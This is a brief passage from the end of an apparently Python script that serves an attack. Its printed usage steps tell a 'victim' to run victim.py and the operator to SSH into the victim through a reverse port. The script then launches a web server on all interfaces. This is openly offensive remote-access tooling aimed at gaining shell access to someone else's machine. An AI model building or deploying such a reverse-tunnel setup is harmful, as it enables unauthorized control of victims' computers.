  2. Victim runs: python3 victim.py
  3. SSH to victim: ssh -p {REVERSE_PORT} localhost
==========================================
    """)
    
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
